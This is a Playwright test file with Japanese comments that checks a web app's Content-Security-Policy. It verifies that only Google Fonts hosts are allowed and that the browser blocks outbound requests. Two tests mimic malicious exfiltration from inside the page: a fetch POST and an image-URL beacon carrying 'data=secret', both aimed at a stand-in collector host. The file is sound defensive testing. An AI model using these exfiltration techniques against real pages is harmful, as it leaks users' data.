/**
 * CSP（Content-Security-Policy。tasks.md 10-6、build/csp.ts）の画面のテスト。
 *
 * ねらいは、万一パッケージに悪いコードが混ざっても、データを外へ送れないようにすること。
 * - 外とつないでよい先が Google Fonts だけになっていること
 * - 外への送り方（fetch・画像の読み込み）が、実際にブラウザに止められること
 *
 * ふつうの操作（画面・Excel出力・バックアップ）が CSP に止められないことは、
 * どのテストでも helpers.ts の cspViolations で確かめている。
 *
 * 止められた先へは通信が出ないので、外の URL は、使われないことが決まっている名前（.invalid）にする。
 */

import { expect, openOnMockupDay, test } from './helpers';

/** 外の、データを受け取る先のつもりの URL（.invalid はどこにもつながらない名前） */
const OUTSIDE_URL = 'https://collector.example.invalid/receive';

test('ビルドした HTML の頭に CSP があり、外とつないでよい先は Google Fonts だけ', async ({
  page,
}) => {
  await openOnMockupDay(page);
  const csp = await page
    .locator('meta[http-equiv="Content-Security-Policy"]')
    .getAttribute('content');
  if (csp === null) throw new Error('CSP の <meta> がありません');

  // 書いていない種類はすべて止め、通信・フォームの送り先は明示して止める
  expect(csp).toContain("default-src 'none'");
  expect(csp).toContain("connect-src 'none'");
  expect(csp).toContain("form-action 'none'");
  // スクリプトは、まとめて許す 'unsafe-inline' ではなく、ハッシュで許す
  expect(csp).toMatch(/script-src 'sha256-[A-Za-z0-9+/=]+'/);
  expect(csp).not.toContain('unsafe-inline');

  // 名前が出てくる外の先は、Google Fonts の2つだけ
  const outsideHosts = new Set(csp.match(/https:\/\/[^\s;]+/g));
  expect([...outsideHosts].sort()).toEqual([
    'https://fonts.googleapis.com',
    'https://fonts.gstatic.com',
  ]);
});

test('外の URL へ fetch で送ろうとすると、CSP に止められる', async ({ page, cspViolations }) => {
  await openOnMockupDay(page);

  // ページの中から、データを付けて外へ送ろうとする（悪いコードのまね）
  const result = await page.evaluate(async (url) => {
    try {
      await fetch(url, { method: 'POST', body: 'data' });
      return '送れた';
    } catch {
      return '止められた';
    }
  }, OUTSIDE_URL);
  expect(result).toBe('止められた');

  // 止めたのが CSP（connect-src）であること。コンソールの知らせは少し遅れて届くことがあるので、届くまで待つ
  await expect.poll(() => cspViolations.join('\n')).toContain('connect-src');
  // わざと起こした違反なので、確かめた後に一覧を空にする（空でないと、テストの後の確かめで失敗する）
  cspViolations.splice(0);
});

test('外の URL の画像を読み込ませて送ろうとしても、CSP に止められる', async ({
  page,
  cspViolations,
}) => {
  await openOnMockupDay(page);

  // 画像の URL にデータを付けて読み込ませる送り方。fetch を止めても、画像で送られることがあるので確かめる
  const result = await page.evaluate(
    (url) =>
      new Promise<string>((resolve) => {
        const image = new Image();
        image.onload = () => resolve('読み込めた');
        image.onerror = () => resolve('止められた');
        image.src = `${url}?data=secret`;
      }),
    OUTSIDE_URL,
  );
  expect(result).toBe('止められた');

  // 画像は img-src を書いていないので、default-src 'none' で止まる
  await expect.poll(() => cspViolations.join('\n')).toContain('default-src');
  cspViolations.splice(0);
});
